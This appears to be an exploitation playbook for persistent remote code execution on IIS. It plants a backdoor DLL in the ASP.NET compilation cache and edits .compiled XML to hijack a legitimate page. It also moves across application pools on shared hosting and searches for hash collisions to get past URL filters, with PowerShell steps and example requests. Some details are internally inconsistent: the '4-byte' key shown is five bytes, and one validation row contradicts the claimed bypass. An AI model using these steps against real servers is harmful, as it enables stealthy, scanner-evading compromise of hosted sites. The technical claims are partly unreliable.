# ASP.NET Compilation Cache Backdoor (Stealthy Webshell via Temporary ASP.NET Files)

- **CVE Reference:** CVE-2020-1476 (URL filter bypass variant)
- **Severity:** P1 — Persistent RCE; evades webshell scanners and FIM
- **Target:** IIS + ASP.NET (any version using compilation cache)

## Overview

When IIS first serves ASPX, compiles to DLL, stores in per-app cache `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\`. Manipulating cache files (vs web root):

1. Plant stealthy backdoor DLL — executes when legitimate ASPX URL hit (no web root mods)
2. Code exec when web root write-protected (write directly to cache)
3. Escape AppPool isolation in shared hosting → other apps
4. Bypass URL-based WAF/filter via 4-byte cache key collisions (CVE-2020-1476)

No web root files touched. Most scanners/FIM ignore cache dir.

## Indicators of Vulnerability

- IIS + ASP.NET (Framework v2/v4; check `X-Powered-By`, `X-AspNet-Version`, `.aspx` extensions)
- Arbitrary file write to any path — web root write **not** required
- Shared hosting: multiple sites in separate AppPools on same OS
- `Temporary ASP.NET Files\` world-writable to `BUILTIN\IIS_IUSERS` (IIS design)

## Exploitation Methodology

### Step 1 — Compilation Cache Layout

For `http://target.example.com/index.aspx`:
```
AppID:         /LM/W3SVC/1/ROOT
Cache root:    C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\
Cache dir:     <root>\<hash1>\<hash2>\
```

| File | Role |
|------|------|
| `*.compiled` | XML mapping virtual path → assembly + type |
| `App_Web_*.dll` | Compiled page assembly |
| `hash\hash.web` | IIS/web.config hash; changes trigger recompile |
| `preStartInitList.web` | Assemblies loaded before AppPool init |

### Step 2 — Calculate Cache Path

```powershell
# hash1 = hash of AppID string (e.g. "/LM/W3SVC/1/ROOT")
# hash2 = hash of physical root path (e.g. "C:\inetpub\wwwroot")

Get-ChildItem "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\" |
    Select-Object Name

Get-ChildItem "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\*\*\*.compiled" |
    Select-String "virtualPath"
```

### Step 3 — Plant Backdoor DLL (Vector 1: Stealthy Webshell)

```powershell
$cacheDir = "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\<hash1>\<hash2>\"

Copy-Item .\App_Web_backdoor.dll "$cacheDir\App_Web_about.dll"

[xml]$compiled = Get-Content "$cacheDir\about.aspx.compiled"
$compiled.preserve.assembly = "App_Web_about"
$compiled.Save("$cacheDir\about.aspx.compiled")

# Trigger: GET http://target.example.com/about.aspx → backdoor executes
# No web root file created or modified
```

### Step 4 — Write-Protected Web Root (Vector 2)

Cache writable by `IIS_IUSERS` regardless of web root ACLs.

```powershell
(Get-Acl "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files").Access |
    Where-Object { $_.IdentityReference -match "IIS_IUSERS" }
# Expected: BUILTIN\IIS_IUSERS, FileSystemRights=Modify
```

### Step 5 — Cross-AppPool Lateral Movement in Shared Hosting (Vector 3)

ApplicationPoolIdentity accounts implicitly in `BUILTIN\IIS_IUSERS` → any AppPool can write to any other AppPool's cache.

```powershell
Get-ChildItem "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\" -Recurse -Filter "*.compiled" |
    Select-Object FullName

Copy-Item .\App_Web_backdoor.dll `
    "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\site2\<hash1>\<hash2>\App_Web_index.dll"
# Accessing http://site2.example.com/index.aspx now executes backdoor
```

### Step 6 — URL Filter Bypass via Cache Key Collision (Vector 4 / CVE-2020-1476)

ASP.NET cache uses **4-byte hash** of virtual path → birthday collisions trivial:

```
/admin/index.aspx       → cache key: 0xA583524842   (blocked by WAF)
/a583524842/index.aspx  → same cache key             (not blocked)
```

```powershell
$blockedPath = "/admin/index.aspx"
$targetHash  = Get-AspNetCacheHash $blockedPath

for ($i = 0; $i -lt [int]::MaxValue; $i++) {
    $candidate = "/x${i}/index.aspx"
    if ((Get-AspNetCacheHash $candidate) -eq $targetHash) {
        Write-Host "Collision found: $candidate"
        break
    }
}
```

## Example Requests

**Trigger backdoor:**
```
GET /about.aspx HTTP/1.1
Host: target.example.com

HTTP/1.1 200 OK
# Backdoor output rendered; no .aspx file exists in web root
```

**Cache path for Default Web Site:**
```
Physical path:  C:\inetpub\wwwroot
AppID:          /LM/W3SVC/1/ROOT
Compiled file:  about.aspx.compiled
DLL:            App_Web_about.dll
```

**`about.aspx.compiled`:**
```xml
<?xml version="1.0" encoding="utf-8"?>
<preserve resultType="3" virtualPath="/about.aspx" hash="0x..." filehash="0x..."
          flags="110000" assembly="App_Web_about" type="ASP.about_aspx">
  <filedeps>
    <filedep name="C:\inetpub\wwwroot\about.aspx" />
  </filedeps>
</preserve>
```

## Validation

| Test | Expected Result |
|------|----------------|
| Request `/about.aspx` after DLL swap | Backdoor executes |
| Check web root for new `.aspx` | None |
| Run webshell scanner against web root | No detections |
| Check `Temporary ASP.NET Files` ACL | `IIS_IUSERS` Modify |
| Request collision path for blocked URL | Blocked page served |

## Key Takeaways

- `Temporary ASP.NET Files` world-writable to `IIS_IUSERS` by design — shared-cache attack surface in multi-tenant
- Backdoors survive web root deployments unless `aspnet_compiler -f` or IIS reset with cache flush
- 4-byte virtual-path hash = structural weakness enabling collision-based bypass
- Post-exploitation: enumerate `Temporary ASP.NET Files` for `.compiled` XML — provides exact assembly name + type
- Detection: monitor cache dir for `.dll` writes not preceded by web root `.aspx` change; alert on `.compiled` mods not from `w3wp.exe`/`csc.exe`
